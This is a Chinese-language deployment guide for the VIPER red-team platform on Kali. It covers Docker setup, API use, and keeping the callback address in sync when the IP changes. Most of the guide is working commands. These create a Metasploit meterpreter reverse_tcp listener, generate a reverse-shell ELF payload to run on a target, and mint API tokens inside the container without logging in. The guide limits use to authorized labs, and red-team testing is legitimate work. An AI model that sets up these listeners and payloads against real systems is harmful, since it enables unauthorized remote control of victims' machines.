# Kali 环境 VIPER 部署与监听回连最佳实践

> 面向任意 Kali 目标主机的可复用实践（已在 192.168.18.129 / Kali Rolling 验证）。
> 平台：VIPER（FunnyWolf/Viper，AI 红队平台）；形态：Docker 单容器（内置 Django + Redis + nginx + Metasploit RPC）。
> 参考：[Source: https://www.viperrtp.com/zh/guide/getting_start, 2026]、[Source: https://github.com/FunnyWolf/Viper, 2026]

## 0. 核心结论（先读）

1. **网络模式一律用 `network_mode: "host"`**。VIPER 的监听由容器内 msfrpcd 发起，bridge + 端口映射既会丢来源 IP、又要逐端口映射，且 macOS/Docker Desktop 有端口段限制；host 模式下监听直接绑定宿主机 `0.0.0.0`，**任意端口可用**，DHCP 换 IP 也不影响监听本身。
2. **Web 端口固定容器内 60000**（nginx），host 模式下即 `https://<本机IP>:60000/`。自签证书，浏览器手动放行一次即可。
3. **回连地址是全局配置**（平台设置→通用配置→回连地址）。所有新建监听/载荷默认取它。它是应对 DHCP/NAT↔桥接切换的关键变量，配合自动同步脚本即可"动态适应"。
4. **API 的两个已知坑**：监听/载荷接口 body 必须用 `{"opts": {...}}` 包裹；生成载荷需顶层 `mname`。否则视图层报 `'NoneType' object has no attribute 'get'`。
5. **每次容器重启都会重置 Web 密码并清空 DRF Token**（平台设计），自动化需能重签 token（见 §5）。

## 1. 参数区（按需替换）

| 项 | 建议值 | 说明 |
| --- | --- | --- |
| 部署目录 | `/root/VIPER` | compose 必须在此目录执行（`${PWD}` 依赖） |
| 镜像 | `registry.cn-shenzhen.aliyuncs.com/toys/viper:latest` | 国内阿里云仓库，勿直连 Docker Hub |
| 网络 | `network_mode: "host"` | 见 §0 |
| Web | `https://<本机IP>:60000/` | 账号 `root`，密码为 compose `command` 值（如 `Viper@2028`） |
| 数据卷 | `loot/ db/ module/ log/ nginxconfig/ elasticsearch/` | 全部落在 `/root/VIPER/` 下，便于持久化与备份 |
| 回连地址 | 本机当前 IP（或可达域名） | 由自动同步维护，见 §6 |
| 监听端口 | 任意空闲端口（示例 43210） | 避开 60000 及系统占用 |

## 2. 前置检查

```bash
docker version                       # ≥ 24 推荐
df -h /                              # 空闲 ≥ 5G
sysctl vm.max_map_count              # 建议 262144（elasticsearch）
ss -tlnp | grep 60000                # 确认端口未被占用
curl -sk -o /dev/null -w '%{http_code}\n' https://<IP>:60000/   # 已有部署时探测
```

## 3. 部署（幂等）

`/root/VIPER/docker-compose.yml`：

```yaml
services:
  viper:
    image: registry.cn-shenzhen.aliyuncs.com/toys/viper:latest
    container_name: viper-c
    privileged: true
    network_mode: host          # 关键：不要写 ports 段
    restart: always
    volumes:
      - ${PWD}/loot:/root/.msf4/loot
      - ${PWD}/db:/root/viper/Docker/db
      - ${PWD}/module:/root/viper/Docker/module
      - ${PWD}/log:/root/viper/Docker/log
      - ${PWD}/nginxconfig:/root/viper/Docker/nginxconfig
      - ${PWD}/elasticsearch:/var/lib/elasticsearch
    ulimits:
      nofile: { soft: 65534, hard: 65534 }
      nproc:  { soft: 65534, hard: 65534 }
    command: ["Viper@2028"]     # 初始/重置后的 Web 密码，按需修改
```

```bash
cd /root/VIPER
docker compose up -d             # 首次约 15~30s 完成初始化
docker compose ps
docker compose logs -f --tail 50 # 观察启动过程
```

停止/重建：`docker compose down` / `docker compose up -d --force-recreate`。
升级镜像：`docker compose pull && docker compose up -d --force-recreate`。

## 4. 首次配置与账户

1. 浏览器打开 `https://<本机IP>:60000/`（自签证书点"高级→继续"）。
2. 登录 `root` / `Viper@2028`（与 compose `command` 一致；忘记时以 compose 为准）。
3. **平台设置 → 通用配置 → 回连地址**：填入本机当前 IP，点「更新」。这是最重要的一步——留空会导致后续建监听报 500。
4. （可选）平台设置 → 许可管理确认授权状态；社区版即可满足基础监听/载荷。
5. 记录密码与本次的 API Token（见 §5），存放于安全位置。

## 5. API 使用（自动化必读）

**Token**：DRF Token 认证。容器重启/改密后旧 Token 被清空，需在容器内重签（无需登录）：

```bash
TOKEN=$(docker exec viper-c bash -lc "cd /root/viper && python3 manage.py shell -c \"from rest_framework.authtoken.models import Token;from django.contrib.auth.models import User;u=User.objects.get(username='root');print(Token.objects.get_or_create(user=u)[0].key)\"" | grep -oE '[0-9a-f]{40}' | tail -1)
```

**创建监听**（body 必须 `opts` 包裹；`LPORT` 任意空闲端口）：

```bash
curl -sk -X POST https://127.0.0.1:60000/api/v1/msgrpc/handler/ \
  -H "Authorization: Token $TOKEN" -H 'Content-Type: application/json' \
  -d '{"opts":{"PAYLOAD":"linux/x64/meterpreter/reverse_tcp","LHOST":"<本机IP>","LPORT":43210,"HandlerName":"revtcp_43210"}}'
# 期望 {"code":201,"msg_zh":"新建监听成功"}，随后 ss -tlnp 可见 0.0.0.0:43210
```

**生成 PE/ELF**（`mname` + 完整 opts + `Format:AUTO`；响应是 ELF 二进制流，不是 JSON）：

```bash
# opts 直接取该监听的完整配置（GET /api/v1/msgrpc/handler/），补 "Format":"AUTO"
curl -sk -X POST https://127.0.0.1:60000/api/v1/msgrpc/payload/ \
  -H "Authorization: Token $TOKEN" -H 'Content-Type: application/json' \
  -d '{"mname":"linux/x64/meterpreter/reverse_tcp","opts":{...完整监听配置...,"Format":"AUTO"}}' -o rev.elf
chmod +x rev.elf && ./rev.elf     # 在目标执行即回连上线
```

**设置/读取回连地址**：

```bash
curl -sk -X POST https://127.0.0.1:60000/api/v1/core/setting/ -H "Authorization: Token $TOKEN" \
  -H 'Content-Type: application/json' \
  -d '{"kind":"common","tag":"default","setting":{"lhost":"<新IP>","nuclei_rate_limit":1000,"nuclei_levels":["high","critical"]}}'
# 成功码 215；校验：GET /api/v1/core/setting/?kind=lhost
```

**UI 删除监听**：监听载荷页 → 行内「删除」（即时生效，无二次确认）。
**API 删除监听**不稳定（destroy 视图参数因版本而异），优先用 UI。

## 6. DHCP/NAT↔桥接切换的自适应方案

**问题**：payload 的内嵌 LHOST 在生成时确定；IP 一变，旧 payload 全部失效，新 payload 若还用旧全局地址也连不回。

**方案**：`/root/VIPER/autoadapt/lhost_sync.py` + systemd timer，每 60s 检测主网卡 IP，变化即经 API 更新全局回连地址并校验、写日志。Web 侧天然自适应（host 网络 + `0.0.0.0`）。

脚本要点（完整版见目标机 `/root/VIPER/autoadapt/lhost_sync.py`）：

```python
# 取主 IP：ip -4 -o addr show，跳过 lo/docker/br-/127./169.254.
# 与 /root/VIPER/autoadapt/.current_lhost 比较；相同则退出（幂等）
# 变化时：读现有 common 配置 -> 仅替换 lhost -> POST core/setting（成功码 215）-> GET kind=lhost 校验 -> 写回 state
# Token：容器内 manage.py shell 重签（见 §5）
```

部署：

```bash
# viper-lhost-sync.service (oneshot): ExecStart=/usr/bin/python3 /root/VIPER/autoadapt/lhost_sync.py
# viper-lhost-sync.timer: OnBootSec=90 / OnUnitActiveSec=60
systemctl daemon-reload && systemctl enable --now viper-lhost-sync.timer
```

验证：手工执行一次 `python3 /root/VIPER/autoadapt/lhost_sync.py`；或临时把 `.current_lhost` 改成假 IP 再执行，观察自动恢复。

**切换网络后的标准动作**：等待 ≤60s（或手工跑一次脚本）→ UI 重新「生成PE/ELF」→ 在目标执行。旧监听行的 LHOST 显示为历史值属预期，必要时新建监听。

## 7. 验证清单（交付前逐项过）

- [ ] `docker compose ps` 容器 Up；`tail /root/VIPER/log/viper.log` 出现 `[+] viper startup completed`
- [ ] `curl -sk -o /dev/null -w '%{http_code}' https://127.0.0.1:60000/` = 200
- [ ] 浏览器从**另一台机器**登录成功（验证非 localhost 访问）
- [ ] `ss -tlnp | grep <LPORT>` 看到 `0.0.0.0:<LPORT>`（ruby/msfrpcd 进程）
- [ ] 生成的 ELF/EXE 在靶机执行后，VIPER 主机列表出现对应 IP（心跳），会话可交互
- [ ] 伪造 IP 变化测试：`echo 10.0.0.1 > .current_lhost && python3 lhost_sync.py` → 日志出现"已更新"且 `GET ?kind=lhost` 为新 IP
- [ ] `systemctl is-active viper-lhost-sync.timer` = active

## 8. 排障表

| 现象 | 原因 / 处理 |
| --- | --- |
| Web 打不开 / 连接拒绝 | 容器未起；或误加了 `ports:` 与 host 模式混用；`ss -tlnp \| grep 60000` 确认 |
| HTTP 访问被跳转/497 | 平台强制 HTTPS（`error_page 497`），正常现象，用 `https://` |
| 建监听 500 `'NoneType' ... 'get'` | ① body 未用 `opts` 包裹；② 「回连地址」为空（先在通用配置保存） |
| 生成载荷 500 | opts 缺 `mname`/`Format` 或字段不全；参照 UI「生成PE/ELF」请求体 |
| token 失效 `Incorrect authentication credentials` | 容器重启/change_password 后 token 被清，按 §5 重签 |
| payload 列表接口 500（`PayloadView ... queryset`） | 该镜像版本视图缺陷，不影响监听/生成/会话，忽略 |
| 切网后旧 payload 不回连 | 内嵌旧 LHOST，重新生成；确认 `lhost_sync.log` 有更新记录 |
| 端口被占 | 更换 LPORT；host 模式下任意空闲端口均可（避开 60000） |
| 远程命令含 `=` 开头参数报错 | Kali 默认 zsh 的 equals-expansion；批量操作用 `bash -lc` 包裹 |

## 9. 安全边界与合规

- 仅限**授权实验环境**使用；监听与 Web 均暴露 `0.0.0.0`，置于不可信网络前需加防火墙/安全组白名单。
- Web 密码随 compose `command` 每次启动重置；生产化请改为强口令并纳入密钥管理。
- 自签证书仅适合内网；对外场景应挂可信证书或经反代。
- payload/会话/日志属实验数据，注意存放与清理，勿外发。

## 10. 附录：路径与命令速查

| 用途 | 位置 |
| --- | --- |
| 部署根目录 | `/root/VIPER`（compose、数据卷、日志） |
| Web 日志 | `/root/VIPER/log/{viper.log,access.log,error.log,uvicorn.log,puma.log,viperpython.log}` |
| 平台配置 | 平台设置→通用配置（回连地址）；API `core/setting/?kind=common\|lhost\|handlerconf` |
| 自适应脚本 | `/root/VIPER/autoadapt/lhost_sync.py`、`.current_lhost`、`lhost_sync.log` |
| 定时器 | `systemctl status viper-lhost-sync.timer` |
| 证书 | `/root/VIPER/nginxconfig/server.crt` / `server.key`（自签） |
| 容器维护 | `docker compose -f /root/VIPER/docker-compose.yml {ps,restart,down,up -d}` |

常用命令：

```bash
systemctl restart viper-lhost-sync.service   # 手工立即同步一次回连地址
docker compose -f /root/VIPER/docker-compose.yml restart   # 重启平台
journalctl -u viper-lhost-sync.service -f                 # 查看同步日志
```
